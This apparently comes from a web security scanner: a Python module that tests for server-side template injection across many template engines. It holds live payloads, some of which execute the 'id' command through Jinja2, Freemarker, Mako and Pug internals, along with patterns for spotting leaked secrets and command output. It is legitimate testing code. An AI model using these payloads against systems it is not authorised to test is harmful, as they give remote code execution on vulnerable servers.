"""
SSTI Attack Module - Server-Side Template Injection detection.
"""

from typing import List
from core.attacks.base_attack import BaseAttack, AttackResult
from core.models import Finding, Severity, FindingSource


class SSTIAttack(BaseAttack):
    """
    Server-Side Template Injection (SSTI) attack module.
    Detects template injection vulnerabilities in various template engines.
    """

    name = "ssti"
    display_name = "Server-Side Template Injection"
    cwe_id = "CWE-1336"
    owasp_category = "A03:2021 Injection"
    finding_source = FindingSource.ATTACK_XSS  # Reuse, or add ATTACK_SSTI to enum

    # Template engine specific payloads
    PAYLOADS = {
        "low": [
            "{{7*7}}",           # Jinja2, Twig
            "${7*7}",            # Freemarker, Velocity
            "#{7*7}",            # Ruby ERB
            "<%= 7*7 %>",        # EJS, ERB
        ],
        "medium": [
            # Basic math expressions
            "{{7*7}}",
            "${7*7}",
            "#{7*7}",
            "<%= 7*7 %>",
            "@(7*7)",            # Razor
            "{php}echo 7*7;{/php}",  # Smarty

            # Jinja2 specific
            "{{config}}",
            "{{self.__class__}}",
            "{{request.application.__globals__}}",

            # Freemarker
            "${T(java.lang.Runtime)}",
            "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}",

            # Velocity
            "#set($x=7*7)$x",

            # Twig
            "{{_self.env.getFilter('system')}}",
        ],
        "high": [
            # All medium payloads plus...
            "{{7*7}}",
            "${7*7}",
            "#{7*7}",
            "<%= 7*7 %>",
            "@(7*7)",
            "{php}echo 7*7;{/php}",

            # Jinja2 RCE attempts
            "{{config}}",
            "{{config.__class__}}",
            "{{config.__class__.__init__}}",
            "{{config.__class__.__init__.__globals__}}",
            "{{''.__class__.__mro__[2].__subclasses__()}}",
            "{{request.application.__globals__.__builtins__}}",

            # Python specific
            "{{[].__class__.__base__.__subclasses__()}}",
            "{{lipsum.__globals__['os'].popen('id').read()}}",

            # Freemarker advanced
            "${T(java.lang.Runtime).getRuntime().exec('id')}",
            "<#assign classloader=object.class.protectionDomain.classLoader>",

            # Thymeleaf
            "${T(java.lang.Runtime).getRuntime().exec('id')}",

            # Pebble
            "{{variable.getClass().forName('java.lang.Runtime')}}",

            # Smarty
            "{php}system('id');{/php}",

            # Mako
            "${self.module.cache.util.os.system('id')}",

            # Jade/Pug
            "#{function(){return global.process.mainModule.require('child_process').execSync('id');}()}",
        ],
    }

    # Detection patterns: (payload_substring, expected_in_response)
    MATH_DETECTION = [
        ("{{7*7}}", "49"),
        ("${7*7}", "49"),
        ("#{7*7}", "49"),
        ("<%= 7*7 %>", "49"),
        ("@(7*7)", "49"),
        ("{php}echo 7*7;{/php}", "49"),
        ("#set($x=7*7)$x", "49"),
    ]

    # Context leak indicators
    CONTEXT_INDICATORS = [
        # Jinja2/Python
        "SECRET_KEY", "DEBUG", "__class__", "__globals__",
        "__builtins__", "__mro__", "subclasses",
        # Java
        "java.lang.Runtime", "ProcessBuilder", "getRuntime",
        # Config dumps
        "'DEBUG':", "'ENV':", "config.py", "settings.py",
    ]

    # RCE success indicators (output of id command)
    RCE_INDICATORS = [
        "uid=", "gid=", "groups=",  # Linux id command
        "root:", "/bin/bash",       # /etc/passwd
    ]

    def get_payloads(self, mutation_level: str = "medium") -> List[str]:
        """Get SSTI payloads based on mutation level."""
        return self.PAYLOADS.get(mutation_level, self.PAYLOADS["medium"])

    def detect_vulnerability(self, result: AttackResult, payload: str) -> bool:
        """
        Detect SSTI vulnerability from response.

        Checks for:
        1. Math expression evaluation (7*7 = 49)
        2. Template context leakage
        3. RCE indicators

        Returns:
            True if vulnerability detected
        """
        if not result.response_body:
            return False

        body = result.response_body

        # Check for math evaluation
        for trigger, expected in self.MATH_DETECTION:
            if trigger in payload and expected in body:
                # Make sure it's not just reflected as string
                if trigger not in body:
                    return True

        # Check for context leakage
        for indicator in self.CONTEXT_INDICATORS:
            if indicator.lower() in body.lower():
                # Verify payload was processed, not just reflected
                if payload not in body or indicator not in payload:
                    return True

        # Check for RCE indicators
        for indicator in self.RCE_INDICATORS:
            if indicator in body:
                return True

        return False

    def _assess_severity(self, result: AttackResult, payload: str) -> Severity:
        """Assess severity based on what was detected."""
        body = result.response_body

        # RCE = CRITICAL
        for indicator in self.RCE_INDICATORS:
            if indicator in body:
                return Severity.CRITICAL

        # Context/config leak = HIGH
        for indicator in self.CONTEXT_INDICATORS[:7]:  # Python/Java indicators
            if indicator.lower() in body.lower():
                return Severity.CRITICAL

        # Math execution = HIGH
        for trigger, expected in self.MATH_DETECTION:
            if trigger in payload and expected in body:
                return Severity.HIGH

        # Generic template processing = MEDIUM
        return Severity.MEDIUM

    def _get_remediation(self) -> str:
        return """
1. Never render user input directly in templates
2. Use auto-escaping features of your template engine
3. Sanitize/validate all user input before template rendering
4. Consider using logic-less templates (Mustache, Handlebars)
5. Run template engine in sandbox mode if available
6. Implement Content Security Policy headers
"""
